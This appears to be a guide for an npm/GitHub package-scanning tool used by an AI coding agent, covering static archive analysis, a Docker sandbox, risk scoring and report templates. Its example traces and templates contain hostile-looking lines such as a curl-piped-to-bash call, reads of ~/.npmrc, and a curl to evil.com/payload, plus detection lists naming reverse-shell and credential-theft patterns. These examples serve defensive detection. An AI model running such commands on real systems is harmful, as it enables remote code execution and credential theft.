# GitVerify Sandbox Execution

Layer 4 provides deep package analysis through two tiers:
- **Tier 1**: Archive analysis (always available, no setup)
- **Tier 2**: Docker sandbox (auto-enabled if Docker installed)

---

## Platform-Specific Paths

Before running any commands, detect the platform and use appropriate paths:

| Platform | Temp Directory | Example |
|----------|---------------|---------|
| Windows | `%TEMP%\gitverify\` (cmd) or `$env:TEMP\gitverify\` (PowerShell) | `C:\Users\you\AppData\Local\Temp\gitverify\` |
| macOS/Linux | `/tmp/gitverify/` | `/tmp/gitverify/` |

**Platform detection:**
```bash
# In bash/shell:
if [[ "$OSTYPE" == "msys" || "$OSTYPE" == "cygwin" || "$OSTYPE" == "win32" ]]; then
    GITVERIFY_TMP="$TEMP/gitverify"
else
    GITVERIFY_TMP="/tmp/gitverify"
fi
mkdir -p "$GITVERIFY_TMP"/{archive,extracted,results}
```

**Windows command equivalents:**
| Unix Command | Windows (PowerShell) Equivalent |
|-------------|-------------------------------|
| `find /path -type f` | `Get-ChildItem -Path /path -Recurse -File` |
| `tar -xzf file.tgz -C /dest` | `tar -xzf file.tgz -C /dest` (works in modern Windows) |
| `xargs -r docker rm -f` | `ForEach-Object { docker rm -f $_ }` |
| `grep pattern file` | `Select-String -Pattern "pattern" -Path file` |
| `curl -sL url -o file` | `Invoke-WebRequest -Uri url -OutFile file` or `curl.exe -sL url -o file` |

Throughout this document, paths use `$GITVERIFY_TMP` as a placeholder. Substitute the platform-appropriate path.

---

## Automated Docker Sandbox (Recommended)

If Docker is installed, use the automation scripts for a single-command sandbox analysis:

```bash
./scripts/gitverify-sandbox.sh /path/to/archive.tar.gz
```

**What it does:**
1. Checks Docker is installed and running
2. Builds a monitoring image (one-time, cached after first run)
3. Creates a hardened container (`--cap-drop=ALL`, `--read-only`, `--pids-limit=256`, `--no-new-privileges`)
4. Copies the archive into the container (no host volume mounts)
5. Starts three monitors: filesystem (`inotifywait`), network (`tcpdump`), processes (`ps`)
6. Runs `npm install` inside the container
7. Collects all monitoring data
8. Destroys the container
9. Analyzes results and outputs structured JSON to stdout

**Configuration (environment variables):**
```bash
GITVERIFY_TIMEOUT=120    # seconds before hard-kill (default: 120)
GITVERIFY_MEMORY=512m    # container memory limit (default: 512m)
GITVERIFY_CPU=0.5        # container CPU limit (default: 0.5)
```

**Output:** Structured JSON with fields: `network_connections`, `processes`, `file_access`, `risk_findings`, `risk_score`, `verdict`. See the JSON schema in the plan documentation.

**Error handling:** If Docker is not installed or not running, the script outputs an error JSON and exits. The Claude Code agent should fall back to manual Tier 1 archive analysis below.

**Security:** The container has zero host filesystem access (no `-v` mounts), all writable areas are RAM-based tmpfs, all capabilities are dropped except NET_RAW (for tcpdump), and the container is killed + removed on exit via a `trap cleanup EXIT`.

---

## Tier 1: Archive Analysis (Default)

Works on any system, no setup required. Downloads and analyzes packages WITHOUT executing them.

### Workflow

#### Step 1: Download Package Archive

**SECURITY CRITICAL:** Do NOT use `git clone` or `npm pack` for downloading:
- `git clone` can trigger `post-checkout` hooks, malicious `.gitattributes` filters, and submodule-based attacks (CVE-2024-32002)
- `npm pack` on a local clone runs `prepack` and `prepare` lifecycle scripts, which can execute arbitrary code

**Safe download methods:**

For GitHub repos:
```bash
# Download archive via GitHub API (no git hooks, no npm scripts, no .git directory)
curl -sL https://github.com/owner/repo/archive/refs/heads/main.tar.gz \
  -o "$GITVERIFY_TMP/archive/repo.tar.gz"
```

For npm packages:
```bash
# Get the pre-built tarball URL from npm registry, then download it
# This downloads the published tarball directly -- no scripts are executed
TARBALL_URL=$(npm view <package-name> dist.tarball)
curl -sL "$TARBALL_URL" -o "$GITVERIFY_TMP/archive/package.tgz"
```

**Why these are safe:**
- GitHub archive API returns a zip/tarball with NO `.git` directory (no hooks possible)
- npm registry tarballs are pre-built artifacts -- downloading them does not execute any scripts
- `curl` only downloads bytes to disk, it executes nothing

#### Step 2: Extract and Inventory

```bash
mkdir -p "$GITVERIFY_TMP/extracted"
tar -xzf "$GITVERIFY_TMP/archive/"*.tgz -C "$GITVERIFY_TMP/extracted"
```

List all files:
```bash
# macOS/Linux:
find "$GITVERIFY_TMP/extracted" -type f

# Windows PowerShell:
Get-ChildItem -Path "$env:TEMP\gitverify\extracted" -Recurse -File
```

#### Step 3: Analyze package.json Scripts

Parse the `scripts` section from package.json:

```json
{
  "scripts": {
    "preinstall": "...",
    "install": "...",
    "postinstall": "...",
    "prepare": "...",
    "prepack": "...",
    "postpack": "..."
  }
}
```

For each lifecycle script, trace what it would do:

| Script Command | Analysis Action |
|----------------|-----------------|
| `node script.js` | Read and analyze script.js for dangerous patterns |
| `sh script.sh` | Read and analyze shell script |
| `curl ... \| bash` | FLAG AS CRITICAL - remote code execution |
| `wget ... && ./` | FLAG AS CRITICAL - download and execute |
| `npx package` | Note: Would download and run external package |
| `tsc` / `webpack` | SAFE - standard build tools |

#### Step 4: Script Tracing

For scripts that run JavaScript files, trace the execution:

```
postinstall: "node scripts/setup.js"
           ↓
Read scripts/setup.js and check for:
  - require('child_process') → FLAG: Can execute system commands
  - require('fs').readFileSync → NOTE: Reads files
  - require('https').request → NOTE: Makes network calls
  - process.env → NOTE: Accesses environment variables
  - eval() / Function() → FLAG: Dynamic code execution
```

Build an execution trace:
```
scripts/setup.js
├─ Line 5: const { exec } = require('child_process')  ← FLAG
├─ Line 12: exec('curl https://example.com/script | bash')  ← CRITICAL
├─ Line 18: fs.readFileSync(process.env.HOME + '/.npmrc')  ← FLAG
└─ Line 24: fetch('https://api.example.com', { body: data })  ← FLAG
```

#### Step 5: Full Code Scan

Apply ANALYSIS.md patterns to ALL extracted files:
- JavaScript/TypeScript files
- Shell scripts
- Python files (if any)
- Configuration files
- GitHub Actions workflow files (.github/workflows/)

Check for:
- Obfuscated code (base64, hex encoding, _0x variables)
- Hardcoded credentials
- Suspicious URLs
- Data exfiltration patterns
- Reverse shell signatures
- Malicious .npmrc or .yarnrc (custom registry redirects)

---

## Tier 2: Docker Sandbox (Auto-Enabled)

Automatically activates if Docker is detected. Provides actual runtime monitoring.

### Docker Detection

```bash
# Check if Docker is available
docker --version 2>/dev/null
if [ $? -eq 0 ]; then
    echo "Docker available - enabling sandbox execution"
else
    echo "Docker not found - using archive analysis only"
fi
```

### If Docker Not Found - Interactive Flow

Ask the user if they want to install Docker:

```
Docker is not installed on your system.

For the deepest security analysis, Docker allows GitVerify to:
- Actually RUN the package in complete isolation
- Monitor real network connections
- Track file system access
- Capture spawned processes

Would you like to install Docker for enhanced scanning?
```

**Options:**
1. **"Yes, help me install Docker"** → Provide OS-specific instructions
2. **"No, static analysis is enough"** → Continue with archive analysis results
3. **"I already have Docker"** → Help troubleshoot

### Docker Installation Instructions

**Windows:**
```
1. Download Docker Desktop: https://docker.com/products/docker-desktop
2. Run the installer (Docker Desktop Installer.exe)
3. Follow the installation wizard
4. Restart your computer when prompted
5. Docker Desktop will start automatically (whale icon in system tray)
```

**Mac:**
```
1. Download Docker Desktop: https://docker.com/products/docker-desktop
2. Choose "Mac with Intel chip" or "Mac with Apple chip"
3. Open the downloaded .dmg file
4. Drag Docker to Applications folder
5. Open Docker from Applications
6. Wait for whale icon to appear in menu bar
```

**Linux:**
```
Follow the official Docker installation guide for your distribution:
https://docs.docker.com/engine/install/

For Ubuntu/Debian: https://docs.docker.com/engine/install/ubuntu/
For Fedora: https://docs.docker.com/engine/install/fedora/
For CentOS: https://docs.docker.com/engine/install/centos/

After installation, add your user to the docker group:
  sudo usermod -aG docker $USER
Then log out and back in for changes to take effect.
```

**NOTE:** Do NOT use `curl | sh` to install Docker. That pattern is exactly what GitVerify flags as a critical security risk (+5 points). Always use the official installer or package manager.

### Docker Sandbox Workflow

#### Step 1: Create Isolated Container

```bash
docker run -d \
  --name gitverify-sandbox-$(date +%s) \
  --network=bridge \
  --memory=512m \
  --cpus=0.5 \
  --rm \
  node:20-slim \
  tail -f /dev/null
```

Container is:
- Memory limited (512MB)
- CPU limited (0.5 cores)
- Network isolated (bridge mode)
- Auto-removed when done

#### Step 2: Set Up Monitoring

```bash
CONTAINER=gitverify-sandbox-xxx

# Install monitoring tools inside the container (these run INSIDE Docker, not on host)
docker exec $CONTAINER bash -c '
apt-get update -qq && apt-get install -y -qq tcpdump procps 2>/dev/null
'

# Start network capture inside the container
docker exec -d $CONTAINER tcpdump -i any -w /tmp/network.pcap 2>/dev/null

# Create process monitor script inside the container
docker exec $CONTAINER bash -c 'cat > /tmp/monitor.sh << "EOF"
while true; do
  ps aux >> /tmp/processes.log
  sleep 1
done
EOF
chmod +x /tmp/monitor.sh'

# Start process monitoring inside the container
docker exec -d $CONTAINER /tmp/monitor.sh
```

Note: All monitoring commands run INSIDE the Docker container, not on the host machine. The /tmp paths here refer to the container's filesystem, not the host's.

#### Step 3: Copy and Install Package

```bash
# Copy the downloaded archive to the container
docker cp "$GITVERIFY_TMP/archive/package.tgz" $CONTAINER:/sandbox/

# Extract and install INSIDE the container (isolated from host)
docker exec $CONTAINER bash -c '
cd /sandbox
tar -xzf package.tgz
cd package
npm install 2>&1 | tee /tmp/install.log
'
```

#### Step 4: Collect Results

```bash
# Stop monitoring
docker exec $CONTAINER pkill tcpdump 2>/dev/null
docker exec $CONTAINER pkill -f monitor.sh 2>/dev/null

# Copy results from container to host temp directory
mkdir -p "$GITVERIFY_TMP/results"
docker cp $CONTAINER:/tmp/network.pcap "$GITVERIFY_TMP/results/"
docker cp $CONTAINER:/tmp/processes.log "$GITVERIFY_TMP/results/"
docker cp $CONTAINER:/tmp/install.log "$GITVERIFY_TMP/results/"

# Destroy container
docker kill $CONTAINER 2>/dev/null
```

#### Step 5: Analyze Results

**Network Analysis:**
```bash
# macOS/Linux:
tcpdump -r "$GITVERIFY_TMP/results/network.pcap" -n 2>/dev/null | \
  grep -E "IP .* > " | \
  awk '{print $5}' | \
  cut -d'.' -f1-4 | \
  sort -u

# Windows: Use Wireshark GUI to open the .pcap file, or:
# docker run --rm -v "$GITVERIFY_TMP/results:/data" nicolaka/netshoot tcpdump -r /data/network.pcap -n
```

Flag connections to:
- Unknown IP addresses
- Non-standard ports
- Domains not in allowlist

**Process Analysis:**
```bash
# macOS/Linux:
grep -v "node\|npm\|sh\|bash" "$GITVERIFY_TMP/results/processes.log" | \
  awk '{print $11}' | sort -u

# Windows PowerShell:
Select-String -Path "$env:TEMP\gitverify\results\processes.log" -NotMatch "node|npm|sh|bash"
```

Flag processes like:
- curl, wget (downloading)
- nc, netcat (reverse shells)
- python, perl, ruby (script execution)

**Install Log Analysis:**
```bash
# macOS/Linux:
grep -iE "curl|wget|chmod|sudo|password|token|secret" "$GITVERIFY_TMP/results/install.log"

# Windows PowerShell:
Select-String -Pattern "curl|wget|chmod|sudo|password|token|secret" -Path "$env:TEMP\gitverify\results\install.log"
```

---

## Risk Scoring

**Canonical scoring is defined in SKILL.md. These values MUST match the master table there.**

### Tarball Analysis Findings

| Finding | Points | Severity |
|---------|--------|----------|
| curl/wget piped to shell | +5 | CRITICAL |
| chmod +x on downloaded file | +4 | HIGH |
| Reads credential files (.npmrc, .ssh) | +3 | HIGH |
| Accesses process.env + network | +3 | HIGH |
| Base64/hex encoded payload > 500 chars | +3 | HIGH |
| eval() or Function() with variable | +3 | HIGH |
| Obfuscated variable names (_0x) | +3 | HIGH |
| External URL not in allowlist | +1 | MEDIUM |

### Docker Sandbox Findings

| Finding | Points | Severity |
|---------|--------|----------|
| Reads ~/.npmrc or ~/.ssh | +5 | CRITICAL |
| Downloads and executes code | +5 | CRITICAL |
| Connects to unknown external server | +4 | HIGH |
| Spawns curl/wget process | +4 | HIGH |
| Writes to hidden file locations | +3 | HIGH |
| Spawns shell (bash -c, sh -c) | +3 | HIGH |
| Accesses /etc/passwd or similar | +3 | HIGH |
| Unusual network traffic volume | +2 | MEDIUM |

---

## Allowlisted Domains

Network connections to these are expected and not flagged:

```
registry.npmjs.org
registry.yarnpkg.com
github.com
api.github.com
raw.githubusercontent.com
objects.githubusercontent.com
codeload.github.com
```

---

## Report Templates

### Tarball Analysis Report

```markdown
## Layer 4: Package Analysis

### Method: Archive Deep Scan
Docker not detected - using static analysis only.

### Package Contents
- Files extracted: {count}
- Total size: {size}
- Lifecycle scripts found: {count}

### Script Analysis

**preinstall:** (none)

**postinstall:** `node scripts/setup.js`
```
scripts/setup.js:
  Line 12: require('child_process').exec(...)  ← DANGEROUS
  Line 18: fs.readFileSync('~/.npmrc')         ← READS CREDENTIALS
  Line 24: fetch('https://api.example.com')    ← EXTERNAL CALL
```

### Code Scan Results
- High risk patterns: {count}
- Medium risk patterns: {count}
- Suspicious URLs: {list}

### Verdict
Based on static analysis: {CLEAN | SUSPICIOUS | DANGEROUS}

---

Want deeper analysis?
Install Docker to run this package in isolation and monitor real behavior.
[Would you like help installing Docker?]
```

### Docker Sandbox Report

```markdown
## Layer 4: Sandbox Execution

### Method: Docker Container
- Image: node:20-slim
- Duration: {seconds}s
- Exit status: {status}

### Network Activity
| Destination | Port | Status |
|-------------|------|--------|
| registry.npmjs.org | 443 | Expected |
| github.com | 443 | Expected |
| suspicious-domain.com | 443 | UNEXPECTED |

### File System Activity
| Action | Path | Status |
|--------|------|--------|
| READ | /sandbox/node_modules/* | Expected |
| READ | /root/.npmrc | CREDENTIAL FILE |
| WRITE | /tmp/.hidden-config | HIDDEN FILE |

### Process Activity
| Process | Command | Status |
|---------|---------|--------|
| node | npm install | Expected |
| curl | https://evil.com/payload | SUSPICIOUS |

### Behavioral Verdict
{CLEAN | SUSPICIOUS | MALICIOUS}
```

---

## Cleanup

Always clean up after analysis:

```bash
# macOS/Linux:
rm -rf /tmp/gitverify

# Windows cmd:
rmdir /s /q "%TEMP%\gitverify"

# Windows PowerShell:
Remove-Item -Recurse -Force "$env:TEMP\gitverify"

# Kill any orphaned Docker containers (all platforms):
docker ps -a --filter "name=gitverify-sandbox" -q | xargs -r docker rm -f 2>/dev/null

# Windows PowerShell Docker cleanup:
docker ps -a --filter "name=gitverify-sandbox" -q | ForEach-Object { docker rm -f $_ }
```
